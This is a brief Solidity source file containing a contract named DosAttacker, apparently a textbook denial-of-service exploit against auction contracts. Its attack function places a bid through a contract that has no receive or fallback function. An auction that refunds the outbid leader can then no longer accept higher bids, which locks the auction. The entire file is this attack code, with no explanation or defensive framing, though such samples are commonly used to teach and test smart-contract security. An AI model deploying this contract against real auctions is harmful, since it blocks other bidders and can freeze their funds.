// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IAuction {
    function bid() external payable;
}

contract DosAttacker {
    function attack(IAuction auction) external payable {
        auction.bid{value: msg.value}();
    }
}
